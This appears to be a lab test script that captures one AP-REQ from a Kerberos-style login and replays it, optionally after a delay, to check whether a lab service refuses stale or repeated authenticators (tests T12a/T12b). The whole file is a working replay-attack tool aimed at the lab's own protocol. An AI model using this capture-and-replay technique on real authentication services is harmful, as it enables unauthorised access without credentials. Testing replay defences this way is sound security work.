#!/usr/bin/env python3
"""
replay_attack.py - capture one AP-REQ and replay it later (T12a and T12b). LAB ONLY.

    capture : the legitimate user logs in once; the AP-REQ (message 5) that goes
              over the wire is saved to a file. This models an attacker who
              sniffs the branch LAN. The file holds ONLY that message.
    replay  : the attacker sends the saved bytes again, optionally after a delay.
              It uses no password and no key.

    export KRB_PASSWORD=...
    python3 attacks/replay/replay_attack.py capture --target 10.5.1.10:8802
    python3 attacks/replay/replay_attack.py replay  --target 10.5.1.10:8802 --delay 70
"""
import argparse
import json
import os
import socket
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "auth_protocols"))
from kcommon import (  # noqa: E402
    SERVICE_NAME, b64d, derive_user_key, new_nonce, parse_addr, recv_msg, seal, send_msg,
)
import client  # noqa: E402

SAVED = os.path.join(os.path.dirname(os.path.abspath(__file__)), "captured_ap_req.json")


def send_once(target, msg):
    with socket.create_connection(target, timeout=10) as sock:
        send_msg(sock, msg)
        return recv_msg(sock)


def verdict(reply):
    if "error" in reply:
        return "REFUSED (generic error: %s)" % reply["error"]
    return "ACCEPTED (service answered %s)" % reply.get("type")


def capture(args):
    password = args.password or os.environ.get("KRB_PASSWORD")
    if not password:
        sys.exit("set KRB_PASSWORD (the legitimate user's password)")
    k_c = derive_user_key(password, args.user)
    k_c_tgs, tgt = client.as_exchange(parse_addr(args.kdc), args.user, k_c)
    k_c_s, st = client.tgs_exchange(parse_addr(args.kdc), args.user, SERVICE_NAME, tgt, k_c_tgs)
    n3 = new_nonce()
    auth = seal(k_c_s, {"c": args.user, "t": int(time.time())},
                "AP-REQ|%s|%s|%s" % (args.user, SERVICE_NAME, n3))
    msg = {"type": "AP-REQ", "st": st, "n3": n3, "auth": auth}
    reply = send_once(parse_addr(args.target), msg)     # the legitimate use
    print("[capture] legitimate AP-REQ sent to %s -> %s" % (args.target, verdict(reply)))
    with open(SAVED, "w", encoding="utf-8") as f:
        json.dump({"saved_at": int(time.time()), "msg": msg}, f)
    print("[capture] message saved to %s (no password, no key inside)" % SAVED)


def replay(args):
    with open(SAVED, encoding="utf-8") as f:
        saved = json.load(f)
    age = int(time.time()) - saved["saved_at"]
    if args.delay:
        print("[replay] waiting %d s so the timestamp becomes stale ..." % args.delay)
        time.sleep(args.delay)
        age += args.delay
    print("[replay] sending the captured AP-REQ again (message age: %d s) to %s" % (age, args.target))
    reply = send_once(parse_addr(args.target), saved["msg"])
    print("[replay] RESULT: " + verdict(reply))
    sys.exit(0 if "error" not in reply else 1)


def main():
    ap = argparse.ArgumentParser(description="Replay attack for T12 (lab only)")
    sub = ap.add_subparsers(dest="cmd", required=True)
    c = sub.add_parser("capture")
    c.add_argument("--user", default="staff01")
    c.add_argument("--password")
    c.add_argument("--kdc", default="10.5.1.20:8800")
    c.add_argument("--target", required=True, help="service to use legitimately, e.g. 10.5.1.10:8802")
    r = sub.add_parser("replay")
    r.add_argument("--target", required=True)
    r.add_argument("--delay", type=int, default=0)
    args = ap.parse_args()
    capture(args) if args.cmd == "capture" else replay(args)


if __name__ == "__main__":
    main()
